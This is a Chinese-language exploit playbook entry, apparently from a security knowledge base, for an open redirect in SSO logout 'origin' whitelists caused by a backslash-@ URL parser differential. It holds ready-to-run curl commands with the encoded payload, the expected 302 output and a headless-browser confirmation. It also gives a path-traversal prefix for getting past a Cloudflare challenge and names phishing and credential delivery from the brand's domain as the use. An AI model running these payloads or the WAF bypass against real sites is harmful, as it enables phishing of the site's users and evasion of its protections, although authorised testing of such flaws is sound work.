# SSO logout origin 白名单解析差异 → 无鉴权开放重定向

## 原理
服务端对 origin 参数只做「URL 解析后的 host 属于品牌域」白名单判断，用的是非 WHATWG 解析器（PHP parse_url / 自写正则）；浏览器按 WHATWG 把 `\` 视为 path 分隔符、authority 在 `\` 处结束。

    origin = http://<attacker>:<port>\@<brand>/     （URL 编码：%5C%40）

- 服务端：userinfo = `<attacker>:<port>\`，host = `<brand>` ⇒ 白名单放行，原样写入 Location。
- 浏览器：`http://<attacker>:<port>\@<brand>/` 中 authority 到 `\` 结束 ⇒ 真实 host = `<attacker>`，路径 `/@<brand>/`。

## 复现（任选一个接收 origin 回填的 GET 入口：/sso/logout 最稳）
```bash
H='https://<HOST>'
A='http://127.0.0.1.nip.io:18411'          # 可控回显域（或用自控域名）
B='www.<brand>'                             # 白名单里的品牌域

# 基线：站内放行、站外拒绝
curl -sS --noproxy '*' -o /dev/null -D - "$H/sso/logout?origin=https%3A%2F%2F$B%2Fprobe" | grep -i '^location'
curl -sS --noproxy '*' -o /dev/null -D - "$H/sso/logout?origin=https%3A%2F%2Fevil.example%2F"    | grep -i '^location'

# 绕过（payload: $A\@$B/  ，即 A 后接 %5C%40 再写品牌域）
curl -sS --noproxy '*' -o /dev/null -D - "$H/sso/logout?origin=http%3A%2F%2F127.0.0.1.nip.io%3A18411%5C%40www.example-brand.com%2F" | grep -i '^location'
```

命中回显：

    HTTP/2 302
    location: http://127.0.0.1.nip.io:18411\@www.<brand>.com/

## 浏览器确认（必须做，curl 302 不算最终结论）
Playwright headless Chromium，本地 18411 监听并回显 `LANDING-CONTROLLED`，导航同一 URL：

    监听端收到: HOST=127.0.0.1.nip.io:18411  PATH=/@www.<brand>.com/
    DOM = LANDING-CONTROLLED

即浏览器实际把请求打到了验证者域 ⇒ 开放重定向成立，可用于以品牌域为起点的钓鱼页/凭据投递。

## 阴性对照（证明不是「所有 origin 都放行」）
- `origin=https://evil.example/` → 302 回落品牌首页。
- 变形全部被拒：`https://<brand>@evil`、`https://<brand>\@evil`、`https://<brand>:443@evil`、
  `https://<brand>.evil`、`HTTPS://<BRAND>/`、`//evil`、`javascript:` ⇒ 均 302 到品牌首页或 403。
- 登录 POST `/sso/login/do?origin=<同样载荷>` 登录成功但 JSON redirect 被净化为品牌首页：
  该缺陷只在 GET 侧 origin 回填（logout/login/register/sns 登录页）成立，不在登录后跳转。

## 判据 / 边界
- 成立：302 + Location 原样含 `\<attacker>` 且浏览器实际落到攻击者域。
- 不成立：Location 被重写为品牌域（说明做了净化），或含 `\` 的参数直接 400/403。

## 失败常见原因
1. 目标前有 CF Managed Challenge，裸路径先 403 `cf-mitigated: challenge` → 套
   `/.well-known/acme-challenge/..%2f..%2fsso%2flogout?...` 前缀穿越（见 kb 条目 27945）。
2. 服务端对反斜杠先做规范化/拒绝。
3. 只在 POST 登录链路生效，而该链路会二次净化 redirect。
4. 本机有系统代理，未加 `--noproxy '*'`，拿到的是边缘页。